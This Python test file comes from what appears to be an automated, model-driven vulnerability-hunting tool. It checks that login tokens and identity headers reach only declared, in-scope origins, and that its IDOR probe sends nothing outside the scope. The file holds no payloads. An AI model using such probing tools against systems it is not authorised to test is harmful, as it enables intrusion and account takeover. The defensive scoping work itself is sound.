        tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    net = LoginShop()
    net.emit(A, f"token={SECRET}; Path=/; Domain=h.test")
    # accounts.json declares the SAME label elsewhere: it must not survive the login
    _shop_cli(tmp_path, monkeypatch, net, None, model_hunt_identities={"opA": [B, A], "opB": [B]})
    probe = {"identity_self": "opA", "identity_other": "opA"}
    with _mcp(net) as runtime:
        login = {"base": A, "email": "e@h.test", "password": "p", "label": "opA"}
        assert _tool(runtime, "auth_login", login)[0] is False
        for origin in (A, B):
            _tool(runtime, "http_probe", {"url": origin + "/"})
        assert net.cookies() == [None] * 3 and not _leaks(net.seen)
        net.seen.clear()
        error, text = _tool(runtime, "idor_probe", _aim("idor_probe", B, **probe))
        assert error and "IDENTITY_NOT_DECLARED" in text and net.seen == []
        error, _ = _tool(runtime, "idor_probe", _aim("idor_probe", A, **probe))
        assert not error
        assert [r.headers.get("authorization") for r in net.seen] == [f"Bearer {_JWT}"] * 3 + [None]
        assert net.cookies() == [None] * 4


def test_i1081_a_failed_login_leaves_no_cookie(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    net = Shop()  # no token in its answer
    net.emit(A, f"token={SECRET}; Path=/; Domain=h.test")
    _shop_cli(tmp_path, monkeypatch, net, None)
    with _mcp(net) as runtime:
        error, text = _tool(runtime, "auth_login", {"base": A, "email": "e@h.test",
                                                    "password": "p", "label": "opA"})
        assert error and text.startswith("login failed")
        for origin in (A, B):
            _tool(runtime, "http_probe", {"url": origin + "/"})
    assert net.cookies() == [None] * 3 and not _leaks(net.seen)


def test_i1082_auth_login_when_the_scope_is_limited_to_paths(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    net = LoginShop()
    _shop_cli(tmp_path, monkeypatch, net, None)
    config.scope_path("a.h.test").write_text(
        json.dumps({"assets": [A + "/rest/", A + "/o/", B + "/"], "exclusions": []}), "utf-8")
    probe = {"identity_self": "opA", "identity_other": "opA"}
    with _mcp(net) as runtime:
        login = {"base": A + "/", "email": "e@h.test", "password": "p", "label": "opA"}
        assert _tool(runtime, "auth_login", login)[0] is False
        assert _tool(runtime, "idor_probe", _aim("idor_probe", A, **probe))[0] is False
        assert len(_leaks(net.seen)) == 3
        error, text = _tool(runtime, "idor_probe", _aim("idor_probe", B, **probe))
        assert error and "IDENTITY_NOT_DECLARED" in text and len(net.seen) == 5


def test_i1082_xbow_declares_the_origin_of_the_challenge(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    built: list[Any] = []

    def spy(http: HttpClient, sessions: SessionStore) -> Any:
        built.append(sessions)
        return build_runtime_tools(http, sessions)

    monkeypatch.setattr(xbow_solver, "build_runtime_tools", spy)
    xbow._write_challenge(tmp_path, "idor-1")
    result = xbow._solver(xbow.FakeCompose(), tmp_path, xbow._vuln_shop())(
        xbow._challenge(tmp_path, "idor-1"), xbow._CARD)
    assert result.verified_solved is True
    (gate,) = built
    assert isinstance(gate, IdentityGate)
    assert {label: allowed for label, (_, allowed) in gate._admitted.items()} == {
        "alice": {("http", "shop.test", 80)}, "bob": {("http", "shop.test", 80)}}


# --- what the operator sees, and the structure ------------------------------------------------


HINT: Final = (
    "hint: when the scope covers only a path, a bare origin is out of scope: declare the path, "
    "e.g. https://host:port/path/\n")


def test_i1084_the_operator_is_told_how_many_labels_go_nowhere(
        capsys: pytest.CaptureFixture[str]) -> None:
    guard = _guard(A + "/")

    def said(identities: object, declared: object) -> str:
        identity_gate({"identities": identities, "model_hunt_identities": declared}, guard)
        out, err = capsys.readouterr()
        assert out == ""
        return err

    def line(n: int) -> str:
        return (f"accounts.json: {n} identity label(s) without a usable in-scope origin in "
                "'model_hunt_identities': never sent\n")

    one = {"opA": {"X-Id": SECRET}}
    assert said(one, {"opA": [A]}) == said(one, {"opA": ["ftp://h/", 7, A + "/x"]}) == ""
    assert said({}, {}) == ""
    # BH75 (PLAN §BH75.6): what is not loaded is said, and is still not counted
    for shape in (None, ["opA"]):
        assert said(shape, {"opA": [A]}) == (
            "accounts.json: 'identities' ignoré : un objet {label: {en-tête: valeur}} est "
            "attendu\n")
    assert said({"opA": "not headers"}, {}) == (
        "accounts.json: identité 'opA' ignorée : un objet {en-tête: valeur} est attendu\n")
    for useless in (None, [], A, {"0": A}, 7, [7, None], ["nonsense", A + "\t"]):
        assert said(one, {"opA": useless}) == line(1), useless
    assert said(one, {"opA": ["https://out/"]}) == line(1) + HINT  # BH82 (PLAN §BH82.4)
    for table in (None, [A], "opA", {"opB": [A]}):
        assert said(one, table) == line(1), table
    # BH75 (PLAN §BH75.6): an identity without a header is said, before the count
    assert said({**one, "opB": {}, "opC": {}}, {"opB": [A]}) == "".join(
        f"accounts.json: identité '{label}' sans en-tête utilisable : une requête qui la porte "
        "est anonyme\n" for label in ("opB", "opC")) + line(2)
    identity_gate(None, guard)
    assert capsys.readouterr() == ("", "")


_SRC: Final = Path(__file__).resolve().parents[1] / "src" / "bughunter"


def _calls(tree: ast.AST) -> list[tuple[str, ast.Call]]:
    return [(n.func.id if isinstance(n.func, ast.Name) else n.func.attr, n)
            for n in ast.walk(tree)
            if isinstance(n, ast.Call) and isinstance(n.func, ast.Name | ast.Attribute)]


def test_i1087_a_scope_limited_to_a_path_keeps_its_identities(tmp_path: Path) -> None:
    key = _origin_key(A)
    guard = _guard(A + "/o/")
    for declared, usable in ((A + "/o/", True), (A + "/o/1", True), (A, False), (A + "/x/", False),
                             (A + "/o/../x/", False), (B + "/o/", False)):
        gate = IdentityGate(guard)
        assert gate.admit(Identity("opA", {"X-Id": SECRET}), [declared]) is usable, declared
        store = _sessions_opA()
        carrier = resolve_identity_carrier(
            "opA", store, _accounts("opA", [declared]), guard.covers_url)
        assert carrier.allowed == (frozenset({key}) if usable else frozenset()), declared
    # the probe works inside the path; outside it, the scope refuses as ever: nothing is sent
    net = LoginShop()
    scope = parse_scope(json.dumps({"assets": [A + "/o/"], "exclusions": []}))
    guard = ScopeGuard(scope.assets, config.build_policy(scope))
    with HttpClient(guard, client=httpx.Client(transport=net.transport)) as http:
        gate = IdentityGate(guard)
        gate.admit(Identity("opA", {"Authorization": SECRET}), [A + "/o/"])
        idor = build_runtime_tools(http, gate)[0]["idor_probe"]
        args = {"id_self": 1, "id_other": 2, "identity_self": "opA", "identity_other": "opA"}
        idor.run({**args, "url_template": A + "/o/{id}"}, guard, _ctx(tmp_path))
        assert [r.headers.get("authorization") for r in net.seen] == [SECRET] * 3 + [None]
        net.seen.clear()
        with pytest.raises(ScopeViolation) as refused:
            idor.run({**args, "url_template": A + "/x/{id}"}, guard, _ctx(tmp_path))
        assert refused.value.decision.reason == "OUT_OF_SCOPE" and net.seen == []


def test_i1120_a_dropped_origin_comes_with_the_remedy(capsys: pytest.CaptureFixture[str]) -> None:
    covers = _guard(A + "/o/")
    usable = ([A + "/o/"], [A + "/o"], [A + "/o/1"])
    dropped = ([A], [A + "/"], [A + "/x/"], [B], ["nonsense", A])
    count = ("accounts.json: 1 identity label(s) without a usable in-scope origin in "
             "'model_hunt_identities': never sent\n")
    for declared in (*usable, *dropped, None, [], ["nonsense"]):
        accounts = {**_accounts("opA", declared), "identities": {"opA": {"X-Id": SECRET}}}
        identity_gate(accounts, covers)
        assert capsys.readouterr().err == ("" if declared in usable else count + (
            HINT if declared in dropped else "")), declared
        with contextlib.suppress(IdentityOptInError):
            resolve_identity_carrier("opA", _sessions_opA(), accounts, covers.covers_url)
        err = capsys.readouterr().err
        assert err == ("" if declared not in dropped or "nonsense" in declared else
                       "model-hunt identity: 1 declared origin(s) out of scope, not carried\n"
                       + HINT), declared
    # one label the scope stranded is enough, whatever the others declare and in any order
    for table in ({"opA": [A]}, {"opB": [A]}):
        identity_gate({"identities": {"opA": {"X-Id": SECRET}, "opB": {"X-Id": SECRET}},
                       "model_hunt_identities": table}, covers)
        assert capsys.readouterr().err == count.replace(" 1 ", " 2 ") + HINT, table
    # one origin is enough for the gate; --as counts each of them
    both = {**_accounts("opA", [A, B, A + "/o/"]), "identities": {"opA": {"X-Id": SECRET}}}
    identity_gate(both, covers)
    assert capsys.readouterr().err == ""
    resolve_identity_carrier("opA", _sessions_opA(), both, covers.covers_url)
    assert capsys.readouterr().err == (
        "model-hunt identity: 2 declared origin(s) out of scope, not carried\n" + HINT)


@pytest.mark.parametrize("path", ["", "/", "/api/"])
def test_i1121_cli_the_remedy_changes_no_request(
        path: str, site: Any, tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
        capsys: pytest.CaptureFixture[str]) -> None:
    here = site()
    target = _workspace(tmp_path, monkeypatch, here, {"opA": [here.origin + path]})
    config.scope_path(target).write_text(
        json.dumps({"assets": [here.origin + "/api/"], "exclusions": []}), "utf-8")
    assert cli.main(["--model", CARD, "hunt", target, "--as", "opA", "--goal", "look",
                     "--max-steps", "2"]) == 0
    carried = path == "/api/"
    assert [a["cookie"] for a in here.asked] == [COOKIE if carried else None]
    out, err = capsys.readouterr()
    assert "hint" not in out and err == ("" if carried else (
        "accounts.json: 1 identity label(s) without a usable in-scope origin in "
        "'model_hunt_identities': never sent\n" + HINT
        + "model-hunt identity: 1 declared origin(s) out of scope, not carried\n" + HINT))


def test_i1122_the_help_and_the_docs_give_the_same_remedy(
        capsys: pytest.CaptureFixture[str]) -> None:
    with pytest.raises(SystemExit):
        cli.main(["hunt", "--help"])
    assert HINT.removeprefix("hint: ").strip() in " ".join(capsys.readouterr().out.split())
    for name in ("README.md", "SHAKEDOWN.md"):
        text = " ".join((_SRC.parents[1] / name).read_text("utf-8").split())
        assert "`validate` stops" not in text and "INCONCLUSIVE:identity_withheld" in text, name
        assert re.search(r"[Ww]hen the scope covers only a path[^.]*, declare that path", text)


def test_i1085_there_is_one_door() -> None:
    trees = {p.relative_to(_SRC).as_posix(): ast.parse(p.read_text("utf-8"))
             for p in sorted(_SRC.rglob("*.py"))}
    made: dict[str, dict[str, int]] = {"Identity": {}, "SessionStore": {}}
    judged: list[str] = []
    for file, tree in trees.items():
        scopes = [n for n in ast.walk(tree) if isinstance(n, ast.FunctionDef)]
        inner = {id(n) for o in scopes for n in ast.walk(o)
                 if n is not o and isinstance(n, ast.FunctionDef)}
        for scope in scopes:
            if id(scope) in inner:
                continue  # counted with the function around it
            for name, _ in _calls(scope):
                if name in made:
                    where = f"{file}:{scope.name}"
                    made[name][where] = made[name].get(where, 0) + 1
            for node in ast.walk(scope):
                if (isinstance(node, ast.Compare) and isinstance(node.left, ast.Call)
                        and any(n == "_origin_key" for n, _ in _calls(node.left))):
                    judged.append(f"{file}:{scope.name}")
        # nothing at module level either
        assert sum(n in made for n, _ in _calls(tree)) == sum(
            c for t in made.values() for w, c in t.items() if w.startswith(file + ":")), file
    # BH75 (PLAN §BH75.6): one parser makes them, for the gate AND for --as
    assert made["Identity"] == {
        "tools/identity_carrier.py:parse_identities": 1,
        "tools/auth.py:login_juiceshop": 1, "mcp/runtime.py:auth_login": 1}
    # cmd_hunt: the local store of --as, handed to no tool, and the empty one of the auto pass.
    # BH85 (PLAN §BH85.2): _run_lanes_hunt builds one identity-less store for its in-band pass.
    assert made["SessionStore"] == {
        "cli.py:cmd_hunt": 2, "cli.py:_run_pure_autohunt": 1, "cli.py:_run_pure_autovalidate": 1,
        "cli.py:_run_lanes_hunt": 1}
    assert judged == ["tools/identity_carrier.py:_allows"]
    # every file that can name a store: a NEW one stops here, to go through the gate
    assert {f for f, t in trees.items() if any(
        isinstance(n, ast.Name) and n.id == "SessionStore" for n in ast.walk(t))} == {
        "cli.py", "orchestrator/autohunt.py", "orchestrator/tools_registry.py",
        "tools/identity_carrier.py", "tools/replay.py",
        *(f"tools/vuln/{name}.py" for name in PROBES)}
    # who opens the store's own tables
    for table, owner in (("_by_label", "tools/base.py"),
                         ("_admitted", "tools/identity_carrier.py")):
        assert [f for f, t in trees.items() if any(
            isinstance(n, ast.Attribute) and n.attr == table for n in ast.walk(t))] == [owner]


def test_i1085_every_class_that_reads_a_store_is_confined_by_the_registry() -> None:
    reading, used = set(), set()
    for path in sorted((_SRC / "tools" / "vuln").glob("*.py")):
        tree = ast.parse(path.read_text("utf-8"))
        assert not {"HttpClient", "Client", "SessionStore"} & {n for n, _ in _calls(tree)}, path
        imported = {a.name for n in ast.walk(tree) if isinstance(n, ast.Import) for a in n.names}
        assert not imported & {"httpx", "socket", "requests", "urllib.request"}, path
        for cls in (n for n in ast.walk(tree) if isinstance(n, ast.ClassDef)):
            if any(isinstance(n, ast.arg) and n.arg == "sessions" for n in ast.walk(cls)):
                reading.add(cls.name)
        # ``self._http`` is stored, then only ever used as ``self._http.<name>``: never passed on
        parents = {child: n for n in ast.walk(tree) for child in ast.iter_child_nodes(n)}
        for node in ast.walk(tree):
            if isinstance(node, ast.Attribute) and node.attr == "_http":
                if isinstance(node.ctx, ast.Store):
                    continue
                around = parents[node]
                assert isinstance(around, ast.Attribute), (path, node.lineno)
                used.add(around.attr)
    assert used == {"request", "get", "quarantine_exempt"}
    with Shop().client() as http:
        tools = _tools(http, _gate(http, A))
        confined = {t._probe.__name__ for t in tools.values() if hasattr(t, "_probe")}
        assert confined == reading and len(reading) == len(PROBES) == 11
        for name, tool in tools.items():  # what is not confined holds no store at all
            if name not in PROBES:
                assert not any(isinstance(v, SessionStore) for v in vars(tool).values()), name


def test_i1086_the_readme_example_strands_no_label(capsys: pytest.CaptureFixture[str]) -> None:
    text = (_SRC.parents[1] / "README.md").read_text("utf-8")
    (block,) = [b for b in re.findall(r"```json\n(.*?)```", text, re.S) if '"identities"' in b]
    accounts = json.loads(block)
    origins = {o for one in accounts["model_hunt_identities"].values() for o in one}
    gate = identity_gate(accounts, _guard(*(o + "/" for o in origins)))
    assert len(gate._admitted) == 2 and capsys.readouterr().err == ""
    assert "Without it no identity is sent at all" in text


# === I1063 perimeter (PLAN §BH73.8; base = c6cf298, head = the commit that adds this file) ====

_REPO: Final = Path(__file__).resolve().parents[1]
_BASE: Final = "c6cf298"
_CLOSE_SET: Final = {
    "src/bughunter/tools/identity_carrier.py",
    "src/bughunter/tools/recon/http_fetch.py",
    "src/bughunter/tools/recon/http_probe.py",
    "src/bughunter/cli.py",
    "tests/test_model_hunt_identity.py",
    "tests/test_hunter_toolbelt.py",
    "tests/test_escalation_availability.py",
    "tests/test_escalation_notebook.py",
    # BH73 (PLAN §BH73.7/§BH73.9, 2e passe): the two sibling perimeter guards of the new file
    "tests/test_scope_identity.py",
    "tests/test_availability_breaker.py",
    # BH73 (PLAN §BH73.13): the single gate, and the fixtures that now declare their origins
    "README.md",
    "SHAKEDOWN.md",
    "src/bughunter/eval/xbow_solver.py",
    "src/bughunter/mcp/runtime.py",
    "src/bughunter/orchestrator/tools_registry.py",
    "src/bughunter/security/scope_guard.py",
    "tests/_unattended_rig.py",
    "tests/test_cli_cmdi.py",
    "tests/test_cli_cors.py",
    "tests/test_cli_csrf.py",
    "tests/test_cli_idor.py",
    "tests/test_cli_jwt.py",
    "tests/test_cli_nosqli.py",
    "tests/test_cli_open_redirect.py",
    "tests/test_cli_path_traversal.py",
    "tests/test_cli_sqli.py",
    "tests/test_cli_sqli_second_order.py",
    "tests/test_cli_ssti.py",
    "tests/test_cli_xss.py",
    "tests/test_escalation_wiring.py",
    "tests/test_fixed_errors.py",
    "tests/test_halt_engine.py",
    "tests/test_mcp_server.py",
    "tests/test_partial_refused.py",
    "tests/test_replayable_evidence.py",
    "tests/test_request_journal.py",
    "tests/test_routing_single_card_golden.py",
}


def _git(*argv: str) -> subprocess.CompletedProcess[bytes] | None:
    try:
        return subprocess.run(["git", *argv], cwd=_REPO, capture_output=True, check=False)
    except OSError:
        return None


def _lines(out: subprocess.CompletedProcess[bytes] | None) -> set[str]:
    assert out is not None and out.returncode == 0
    return {ln for ln in out.stdout.decode("utf-8").splitlines() if ln.strip()}


def _head() -> str | None:
    out = _git("log", "--no-renames", "--diff-filter=A", "--format=%H", "HEAD", "--",
               "tests/test_model_hunt_identity.py")
    commits = out.stdout.decode("ascii").split() if out is not None and out.returncode == 0 else []
    return commits[-1] if commits else None


def test_i1063_changed_files_are_exactly_the_close_set() -> None:
    probe = _git("cat-file", "-e", f"{_BASE}^{{commit}}")
    if probe is None or probe.returncode != 0:
        pytest.skip("git history unavailable")
    head = _head()
    rev = [head] if head else []
    changed = _lines(_git("diff", "--name-only", "--no-renames", _BASE, *rev))
    if head is None:  # working tree: git diff omits untracked new files
        changed |= _lines(_git("ls-files", "--others", "--exclude-standard", "--", "src", "tests"))
    assert changed - {"PLAN.md"} == _CLOSE_SET
    # tools/http.py is the FROZEN zone (no delta); tools/vuln is untouched.
    for path in ("src/bughunter/tools/http.py", "src/bughunter/tools/vuln"):
        quiet = _git("diff", "--quiet", _BASE, *rev, "--", path)
        assert quiet is not None and quiet.returncode == 0, path
